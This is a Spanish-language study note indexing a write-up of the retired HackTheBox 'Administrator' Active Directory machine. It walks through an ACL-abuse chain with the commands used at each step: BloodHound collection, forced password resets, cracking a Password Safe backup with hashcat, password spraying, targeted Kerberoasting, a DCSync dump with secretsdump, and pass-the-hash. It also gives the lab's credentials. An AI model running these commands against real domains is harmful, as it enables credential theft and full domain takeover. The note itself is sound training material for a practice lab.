---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Administrator"
formato: máquina
leido: 
aliases:
  - HTB Administrator
  - Administrator
tags:
  - dominio/ad
  - plataforma/windows
---

# @htb-administrator

## De qué va

Máquina **Administrator** de HackTheBox (Windows, Controlador de Dominio, dificultad Media, retirada). Box de **assumed breach** (arranca con una credencial dada): toda la cadena es **abuso de ACL** mapeado en BloodHound, saltando de usuario en usuario (`GenericAll` → `ForceChangePassword` → `GenericWrite`) hasta un **DCSync**.

Esto es la **nota índice del writeup** (literatura). El criterio de cada técnica vive en su nota; acá queda la cadena concreta. Datos de un box retirado = públicos, no caducan. Dominio = `administrator.htb` (`10.10.11.X`); atacante = `10.10.14.x`.

## Cadena en una línea

Cred inicial `olivia:ichliebedich` → BloodHound → `olivia` **GenericAll** sobre `michael` (reset pw) → `michael` **ForceChangePassword** sobre `benjamin` → `benjamin ∈ Share Moderators` → **FTP** `Backup.psafe3` → `hashcat -m 5200` → Password Safe con creds → **password spraying** (`netexec`) → `emily` → **GenericWrite** sobre `ethan` → **targeted Kerberoasting** → crack → `ethan` tiene **DCSync** → `secretsdump` → hash de Administrator → **PtH**.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - AD enumeración]]
>
> 1. `nmap` → servicios de DC (88/389/445) + **FTP (21)**, dominio `administrator.htb`.
> 2. Con la credencial de assumed breach, recolecto con BloodHound: `bloodhound-python -d administrator.htb -c All -u olivia -p ichliebedich -ns 10.10.11.X -k`.

^recon

## Cadena de abuso de ACL

> **Técnica:** [[AD - abuso de ACL de objeto]] (candidato) · [[Autenticación - password spraying]] · [[Cracking offline - matriz de referencia]]
>
> 1. **`olivia` → `michael`**: `GenericAll` sobre el objeto usuario = control total → reseteo su pass vía `evil-winrm` + `net user michael <nueva> /domain`.
> 2. **`michael` → `benjamin`**: `ForceChangePassword` → PowerView `Set-DomainUserPassword -Identity benjamin` con las creds de michael.
> 3. **`benjamin` → Password Safe**: pertenece a `Share Moderators`; por **FTP** bajo `Backup.psafe3`. Crack de la master password: `hashcat -m 5200 Backup.psafe3 rockyou.txt` → abre una base con credenciales de dominio.
> 4. **spraying**: `netexec smb 10.10.11.X -u users.txt -p pass.txt` valida cuál sirve → `emily`.

^acl

## Privesc — targeted Kerberoasting → DCSync

> **Técnica:** [[Kerberoasting]] (dirigido) · [[DCSync]] · [[Pass-the-hash]] · [[AD volcado de credenciales - matriz de referencia]]
>
> 1. **`emily` → `ethan`**: `GenericWrite` → **targeted Kerberoasting**: escribo un SPN en `ethan`, pido su TGS y lo crackeo. `targetedKerberoast.py -u emily -p ... -U ethan`. (Si da `KRB_AP_ERR_SKEW`, sincronizar reloj: `ntpdate <DC>`.)
> 2. `hashcat -m 13100` → pass de `ethan` (`limpbizkit`).
> 3. **`ethan` tiene DCSync** (`GetChangesAll`): `secretsdump -just-dc administrator.htb/ethan:limpbizkit@10.10.11.X` → hash NTLM de `Administrator`.
> 4. **Confirma:** `evil-winrm -i 10.10.11.X -u Administrator -H <ntlm>` (PtH) → `root.txt`.

^dcsync

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Kerberoasting]] · [[DCSync]] · [[Pass-the-hash]] · [[Autenticación - password spraying]] · [[Cracking offline - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-administrator`)
- [ ] Candidato a zettel (reincidente): **[[AD - abuso de ACL de objeto]]** — `GenericAll`, `ForceChangePassword`, `GenericWrite` (→ targeted kerberoast) como primitivas de movimiento lateral. Mismo hueco que destapó [[@htb-forest]] con `WriteDacl`. Este box lo pide a gritos.

## Notas

Writeup índice, no monolito (anti-patrón en [[Estructura del vault]]). Administrator es el caso puro de **AD como grafo de ACLs**: ninguna vuln de software, solo permisos mal puestos encadenados en BloodHound. Es el mejor argumento del vault para escribir el zettel de abuso de ACL de objeto. Datos del box son de un retirado público: no es dato de cliente.
